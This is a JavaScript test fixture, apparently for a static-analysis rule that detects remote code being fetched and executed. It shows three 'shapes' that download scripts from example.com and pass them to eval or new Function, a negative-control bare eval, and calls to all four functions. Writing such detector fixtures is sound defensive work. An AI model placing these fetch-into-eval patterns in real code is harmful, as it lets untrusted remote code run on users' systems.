// Pattern A: eval argument syntactically contains fetch(...)
async function shapeA() {
  // eslint-disable-next-line no-eval
  eval(await (await fetch('https://example.com/payload-a.js')).text());
}

// Pattern B: promise chain rooted at fetch ends in eval (callback reference)
function shapeB() {
  fetch('https://example.com/payload-b.js')
    .then((r) => r.text())
    .then(eval);
}

// Pattern B variant: arrow body calls new Function(t)()
function shapeC() {
  fetch('https://example.com/payload-c.js')
    .then((r) => r.text())
    .then((t) => new Function(t)());
}

// Negative control: bare eval with no fetch in subtree — should NOT be reported
// as fetch_into_eval_shape. (It will still be reported as eval_call MEDIUM.)
function negativeControl() {
  // eslint-disable-next-line no-eval
  eval('1 + 1');
}

shapeA();
shapeB();
shapeC();
negativeControl();
